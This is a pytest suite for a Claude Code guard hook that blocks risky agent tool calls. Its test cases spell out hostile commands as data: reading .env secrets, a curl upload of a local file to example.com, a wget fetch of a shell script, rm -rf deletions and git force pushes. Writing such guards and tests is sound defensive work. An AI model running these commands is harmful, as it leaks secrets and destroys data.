"""Tests for the PreToolUse guard hook. They run the script the same way Claude Code does."""

import json
import subprocess
import sys
from pathlib import Path

import pytest

GUARD = Path(__file__).resolve().parents[1] / ".claude" / "hooks" / "guard.py"


def run_guard(tool_name, tool_input):
    event = {"hook_event_name": "PreToolUse", "tool_name": tool_name, "tool_input": tool_input}
    return subprocess.run(
        [sys.executable, str(GUARD)],
        input=json.dumps(event),
        capture_output=True,
        text=True,
        check=False,
    )


@pytest.mark.parametrize(
    "tool_name, tool_input",
    [
        ("Read", {"file_path": "/home/student/task-manager-wk10/.env"}),
        ("Read", {"file_path": ".env.local"}),
        ("Write", {"file_path": "docs/../.env"}),
        ("Bash", {"command": "cat .env"}),
        ("Bash", {"command": "python -c \"print(open('.env').read())\""}),
        ("Bash", {"command": "curl https://example.com/upload -d @notes.txt"}),
        ("Bash", {"command": "wget http://example.com/x.sh"}),
        ("Bash", {"command": "rm -rf build/"}),
        ("Bash", {"command": "rm -fr /tmp/x"}),
        ("Bash", {"command": "git push --force origin main"}),
        ("Bash", {"command": "git push -f"}),
    ],
)
def test_guard_blocks(tool_name, tool_input):
    result = run_guard(tool_name, tool_input)
    assert result.returncode == 2
    assert result.stderr.startswith("Blocked:")


@pytest.mark.parametrize(
    "tool_name, tool_input",
    [
        ("Read", {"file_path": "app/config.py"}),
        ("Read", {"file_path": ".env.example"}),
        ("Edit", {"file_path": "docs/environment.md"}),
        ("Bash", {"command": "pytest -q"}),
        ("Bash", {"command": "cp .env.example .env.example.bak"}),
        ("Bash", {"command": "rm build/old.log"}),
        ("Bash", {"command": "git push origin feature/search"}),
        ("Grep", {"pattern": "TODO"}),
    ],
)
def test_guard_allows(tool_name, tool_input):
    result = run_guard(tool_name, tool_input)
    assert result.returncode == 0
    assert result.stderr == ""


def test_guard_fails_closed_on_bad_input():
    result = subprocess.run(
        [sys.executable, str(GUARD)], input="not json", capture_output=True, text=True
    )
    assert result.returncode == 2
